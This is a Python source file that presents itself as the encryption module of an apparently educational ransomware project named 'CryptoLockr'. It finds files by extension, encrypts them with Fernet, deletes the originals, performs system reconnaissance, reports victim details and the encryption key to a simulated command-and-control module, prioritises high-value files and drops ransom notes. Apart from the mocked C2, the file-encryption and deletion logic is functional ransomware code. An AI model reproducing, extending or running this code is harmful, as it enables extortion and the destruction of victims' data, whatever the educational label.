"""
CryptoLockr Encryption Module

This module handles file encryption using Fernet symmetric encryption.
For educational purposes only.
"""

import os
import base64
import time
import sys
from pathlib import Path
from typing import List, Tuple
from cryptography.fernet import Fernet
from ransom_note import RansomNoteGenerator
from statistics import EncryptionStatistics
from file_priority import FilePrioritizer
from reconnaissance import SystemRecon
from c2_communication import MockC2


class FileEncryptor:
    """Handles file encryption operations."""
    
    def __init__(self):
        """Initialize the FileEncryptor with a new encryption key."""
        self.key = Fernet.generate_key()
        self.cipher = Fernet(self.key)
    
    def save_key(self, key_file: str = "encryption_key.key") -> None:
        """
        Save the encryption key to a file.
        
        Args:
            key_file: Path to save the encryption key
        """
        with open(key_file, 'wb') as f:
            f.write(self.key)
        print(f"[+] Encryption key saved to: {key_file}")
        print(f"[!] KEEP THIS KEY SAFE - You will need it to decrypt files!")
    
    def find_target_files(self, extensions: List[str], directory: str = ".") -> List[Path]:
        """
        Find all files with specified extensions in the directory.
        
        Args:
            extensions: List of file extensions to target (without dots)
            directory: Directory to search (default: current directory)
            
        Returns:
            List of Path objects for matching files
        """
        target_files = []
        dir_path = Path(directory)
        
        for ext in extensions:
            # Ensure extension doesn't have a leading dot
            ext = ext.lstrip('.')
            # Find all files with this extension
            target_files.extend(dir_path.glob(f"*.{ext}"))
        
        # Filter out already encrypted files
        target_files = [f for f in target_files if not f.suffix == '.locked']
        
        return sorted(target_files)
    
    def _print_progress_bar(self, current: int, total: int, file_name: str = "", bar_length: int = 40):
        """
        Print a progress bar for encryption progress.
        
        Args:
            current: Current file number
            total: Total number of files
            file_name: Name of current file being processed
            bar_length: Length of the progress bar
        """
        percent = current / total
        filled_length = int(bar_length * percent)
        bar = '█' * filled_length + '░' * (bar_length - filled_length)
        
        # Truncate filename if too long
        display_name = file_name[:30] + '...' if len(file_name) > 33 else file_name
        
        sys.stdout.write(f'\r[{bar}] {current}/{total} ({percent*100:.1f}%) | {display_name}')
        sys.stdout.flush()
        
        if current == total:
            sys.stdout.write('\n')
            sys.stdout.flush()
    
    def encrypt_file(self, file_path: Path) -> Tuple[bool, str]:
        """
        Encrypt a single file.
        
        Args:
            file_path: Path to the file to encrypt
            
        Returns:
            Tuple of (success: bool, message: str)
        """
        try:
            # Read the original file
            with open(file_path, 'rb') as f:
                file_data = f.read()
            
            # Encrypt the data
            encrypted_data = self.cipher.encrypt(file_data)
            
            # Write encrypted data to new file with .locked extension
            encrypted_path = file_path.with_suffix(file_path.suffix + '.locked')
            with open(encrypted_path, 'wb') as f:
                f.write(encrypted_data)
            
            # Remove the original file
            os.remove(file_path)
            
            return True, f"Encrypted: {file_path.name} -> {encrypted_path.name}"
        
        except Exception as e:
            return False, f"Failed to encrypt {file_path.name}: {str(e)}"
    
    def encrypt_files(self, extensions: List[str], directory: str = ".", dry_run: bool = False, generate_ransom_note: bool = True, use_prioritization: bool = True, generate_report: bool = True, perform_recon: bool = True, simulate_c2: bool = True) -> dict:
        """
        Encrypt all files with specified extensions in the directory.
        
        Args:
            extensions: List of file extensions to target
            directory: Directory to search
            dry_run: If True, only simulate the operation
            generate_ransom_note: If True, generate ransom notes after encryption
            use_prioritization: If True, sort files by priority
            generate_report: If True, generate encryption statistics report
            perform_recon: If True, perform system reconnaissance
            simulate_c2: If True, simulate C2 communications
            
        Returns:
            Dictionary with operation statistics
        """
        target_files = self.find_target_files(extensions, directory)
        
        results = {
            'total': len(target_files),
            'successful': 0,
            'failed': 0,
            'messages': [],
            'encrypted_files': []
        }
        
        if len(target_files) == 0:
            results['messages'].append(f"[!] No files found with extensions: {', '.join(extensions)}")
            return results
        
        # Perform reconnaissance (like real ransomware)
        recon = None
        c2 = None
        
        if perform_recon and not dry_run:
            print(f"\n[*] Phase 1: System Reconnaissance")
            print(f"{'─'*60}")
            recon = SystemRecon()
            recon_data = recon.perform_full_recon()
            recon.save_report(os.path.join(directory, "recon_report.txt"))
        
        # Initialize C2 communication
        if simulate_c2 and not dry_run:
            print(f"\n[*] Phase 2: C2 Communication")
            print(f"{'─'*60}")
            c2 = MockC2(os.path.join(directory, "c2_communication.log"))
            
            # Initial beacon
            if recon:
                victim_info = {
                    'victim_id': recon.recon_data.get('victim_id', 'UNKNOWN'),
                    'hostname': recon.recon_data['system']['hostname'],
                    'username': recon.recon_data['system']['username'],
                    'os': recon.recon_data['system']['platform']
                }
            else:
                import socket
                victim_info = {
                    'victim_id': f"{os.getlogin()}@{socket.gethostname()}",
                    'hostname': socket.gethostname(),
                    'username': os.getlogin(),
                    'os': 'UNKNOWN'
                }
            
            c2_response = c2.beacon_home(victim_info)
            c2.report_encryption_start(len(target_files), extensions)
        
        # Initialize statistics and prioritization
        stats = EncryptionStatistics() if generate_report else None
        prioritizer = FilePrioritizer() if use_prioritization else None
        
        # Show prioritization analysis
        if prioritizer and not dry_run:
            print(f"\n[*] Phase 3: Target Analysis & Prioritization")
            print(f"{'─'*60}")
            prioritizer.print_priority_summary(target_files)
            target_files = prioritizer.sort_by_priority(target_files)
            print(f"\n[*] Files will be encrypted in priority order (highest value first)")
        
        print(f"\n[*] Phase 4: File Encryption")
        print(f"{'─'*60}")
        print(f"[*] Found {len(target_files)} file(s) to encrypt")
        
        if dry_run:
            print("[*] DRY RUN MODE - No files will be encrypted")
            for file_path in target_files:
                print(f"    Would encrypt: {file_path.name}")
                results['messages'].append(f"Would encrypt: {file_path.name}")
            return results
        
        print(f"[*] Starting encryption with progress visualization...\n")
        
        # Actual encryption
        for idx, file_path in enumerate(target_files, 1):
            # Show progress bar
            self._print_progress_bar(idx, len(target_files), file_path.name)
            # Track statistics before encryption
            if stats:
                stats.add_file(file_path, success=True)
            
            # Add small delay to simulate encryption time (more realistic)
            time.sleep(0.1)
            
            success, message = self.encrypt_file(file_path)
            results['messages'].append(message)
            
            if success:
                results['successful'] += 1
                results['encrypted_files'].append(file_path.with_suffix(file_path.suffix + '.locked').name)
            else:
                results['failed'] += 1
                if stats:
                    stats.failed_count += 1
                    stats.successful_count -= 1
            
            # Report progress to C2 every 5 files
            if c2 and idx % 5 == 0:
                c2.report_encryption_progress(results['successful'], len(target_files))
        
        # Report to C2 that encryption is complete
        if c2 and results['successful'] > 0:
            # Upload encryption key (simulated)
            key_b64 = base64.b64encode(self.key).decode('utf-8')
            c2.upload_encryption_key(key_b64)
            
            # Report completion
            c2.report_encryption_complete({
                'successful': results['successful'],
                'failed': results['failed'],
                'total_size': stats.total_size if stats else 0
            })
            
            c2.print_summary()
            c2.save_logs()
        
        # Finalize statistics
        if stats:
            stats.finalize()
            stats.print_summary()
        
        # Generate ransom notes if any files were encrypted
        if generate_ransom_note and results['successful'] > 0:
            print(f"\n[*] Generating ransom notes...")
            note_generator = RansomNoteGenerator()
            note_paths = note_generator.generate_all_notes(results['encrypted_files'], directory)
            
            print(f"[+] Ransom notes created:")
            print(f"    HTML: {note_paths['html']}")
            print(f"    TXT:  {note_paths['txt']}")
            results['ransom_notes'] = note_paths
        
        # Generate detailed report
        if generate_report and stats and results['successful'] > 0:
            report_path = os.path.join(directory, "encryption_report.txt")
            stats.save_report(report_path, format="text")
            
            json_report_path = os.path.join(directory, "encryption_report.json")
            stats.save_report(json_report_path, format="json")
        
        return results
